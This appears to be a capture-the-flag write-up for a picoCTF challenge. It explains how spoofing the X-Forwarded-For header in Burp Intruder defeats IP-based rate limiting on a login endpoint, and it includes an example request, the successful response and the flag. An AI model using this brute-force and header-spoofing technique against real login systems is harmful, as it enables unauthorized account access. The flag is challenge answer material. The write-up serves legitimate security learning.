# Challenge Overview
This challenge involved bypassing a basic rate-limiting mechanism on a login endpoint. The application locked out repeated failed login attempts from the same source IP. The goal was to bypass this restriction and successfully authenticate using a known email address.

Target Information

Email: ctf-player@picoctf.org

Backend: Express (Node.js)

Endpoint: POST /login

Rate limiting based on client IP

# Initial Observation
Attempting multiple login requests from the same IP resulted in rate limiting. This indicated that the server was tracking failed login attempts based on the request’s source address.

The challenge hint suggested that the application might still trust user-controlled headers.

# Vulnerability Identification
The login request accepted the HTTP header:

X-Forwarded-For


This header is commonly used to identify the client’s real IP address when requests pass through proxies. However, if a server blindly trusts this header, an attacker can spoof different IP addresses.

This creates a rate-limit bypass vulnerability.

# Exploitation Strategy

Captured a valid login request in Burp Suite

Sent the request to Burp Intruder

Identified two payload positions:

Password field

X-Forwarded-For header

Configured Intruder to:

Iterate through the provided password list

Rotate spoofed IP addresses via X-Forwarded-For

Example request used:
```
POST /login HTTP/1.1
Host: amiable-citadel.picoctf.net:63661
Content-Type: application/json
X-Forwarded-For: 238.35.138.45

{"email":"ctf-player@picoctf.org","password":"<password>"}
```

By changing the IP value on every request, the server treated each login attempt as coming from a new source, effectively bypassing the rate limit.

Successful Login
Eventually, one password from the list resulted in a successful response:
```
{
  "success": true,
  "email": "ctf-player@picoctf.org",
  "firstName": "pico",
  "lastName": "player",
  "flag": "picoCTF{xff_byp4ss_brut3_1cc3b76e}"
}
```

# Flag
```
picoCTF{xff_byp4ss_brut3_1cc3b76e}

```
# Conclusion
The application relied on the X-Forwarded-For header to enforce rate limiting without verifying its authenticity. Since this header is user-controlled, it allowed an attacker to spoof different IP addresses and brute-force credentials without restriction.